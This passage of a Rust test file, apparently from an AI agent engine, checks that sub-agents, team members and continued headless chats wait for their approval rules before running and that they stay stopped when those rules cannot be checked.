    RunTeamArgs { session_id: s.id.clone(), task: "CHILD-TASK".into(), members: vec!["model:openai/gpt-x".into()], mode: TeamMode::Parallel, synthesizer: None }
}

/// The first run of a sub-agent and of a team member waits for the rules of its chat, however late they come.
#[tokio::test]
async fn a_child_chat_has_its_rules_before_its_first_run() {
    for team in [false, true] {
        let h = delegating();
        let open = Arc::new(tokio::sync::Semaphore::new(0));
        strict_hook(&h, &open);
        let s = new_session(&h).await;
        let run = if team { h.engine.run_team(team_of_one(&s)).await.unwrap() } else { h.engine.send(SendArgs::text(&s.id, "delegate")).await.unwrap() };
        let child = wait_for_child(&h, &s.id).await;
        for _ in 0..50 {
            tokio::task::yield_now().await;
        }
        assert!(!h.events.lock().unwrap().iter().any(|e| matches!(e, AgentEvent::RunStarted { session_id, .. } if *session_id == child.id)), "it waits");
        open.add_permits(1);
        wait_finished(&h, &run).await;
        assert_eq!(h.gate.asked.load(Ordering::SeqCst), 1, "team {team}: the edit asks");
        assert!(h.tool_calls.lock().unwrap().is_empty());
    }
    // the control: without a hook the global rules count
    let h = delegating();
    let s = new_session(&h).await;
    let run = h.engine.send(SendArgs::text(&s.id, "delegate")).await.unwrap();
    wait_finished(&h, &run).await;
    assert_eq!((h.gate.asked.load(Ordering::SeqCst), h.tool_calls.lock().unwrap().len()), (0, 1));
}

/// Rules that cannot be found out: the sub-agent does not run, also when the hook crashes. The parent is told.
#[tokio::test]
async fn a_child_does_not_run_when_its_rules_cannot_be_checked() {
    for crash in [false, true] {
        let h = delegating();
        h.engine.set_before_child_run(|_| async { Ok(()) });
        // (the second hook replaces the first)
        h.engine.set_before_child_run(move |_| async move {
            assert!(!crash, "the hook crashed");
            Err(PmError::Other("no store".into()))
        });
        let s = new_session(&h).await;
        let run = h.engine.send(SendArgs::text(&s.id, "delegate")).await.unwrap();
        wait_finished(&h, &run).await;
        let child = wait_for_child(&h, &s.id).await;
        assert_eq!(msgs(&h, &child.id).await.len(), 1, "only the task");
        assert!(h.tool_calls.lock().unwrap().is_empty());
        let told = msgs(&h, &s.id).await.iter().flat_map(|m| m.parts.clone()).any(|p| matches!(p, ContentPart::ToolResult { content, is_error: true, .. } if content.contains("was not started")));
        assert!(told, "crash {crash}");
    }
}

/// S2-294: an automation that goes on with a chat waits for the rules of that chat. When they cannot be checked the chat
/// stays as it was. A run that makes its own chat does not ask.
#[tokio::test]
async fn a_continued_chat_does_not_run_when_its_rules_cannot_be_checked() {
    let h = delegating();
    let s = new_session(&h).await;
    let (ok, me) = (Arc::new(std::sync::atomic::AtomicBool::new(false)), Arc::downgrade(&h.engine));
    let answers = ok.clone();
    h.engine.set_before_continued_run(move |id| {
        let (ok, me) = (answers.load(Ordering::SeqCst), me.clone());
        async move {
            if !ok {
                return Err(PmError::Other("the drive does not answer".into()));
            }
            me.upgrade().unwrap().update_session(&id, |s| s.auto_approve = Some(headless_default_policy())).await.map(|_| ())
        }
    });
    let go = |id: Option<String>| h.engine.run_headless("go", None, None, None, id);
    let e = go(Some(s.id.clone())).await.unwrap_err().to_string();
    assert!(e.contains("the drive does not answer"), "{e}");
    assert!(msgs(&h, &s.id).await.is_empty() && h.engine.headless_runs().is_empty());
    go(None).await.unwrap();
    ok.store(true, Ordering::SeqCst);
    go(Some(s.id.clone())).await.unwrap();
    assert!(!msgs(&h, &s.id).await.is_empty());
    assert_eq!(h.store.get_session(&s.id).await.unwrap().unwrap().auto_approve, Some(headless_default_policy()));
}

/// A Stop does not wait for the hook.
#[tokio::test]
async fn a_stop_ends_the_wait_for_the_rules_of_a_child() {
    let h = delegating();
    let open = Arc::new(tokio::sync::Semaphore::new(0));
    strict_hook(&h, &open);
    let s = new_session(&h).await;
    let run = h.engine.run_team(team_of_one(&s)).await.unwrap();
    wait_for_child(&h, &s.id).await;
    assert!(h.engine.cancel(&run));
    let end = wait_finished(&h, &run).await;
    assert!(matches!(end, AgentEvent::RunFinished { stop_reason: StopReason::Cancelled, .. }), "{end:?}");
    assert!(h.tool_calls.lock().unwrap().is_empty());
}
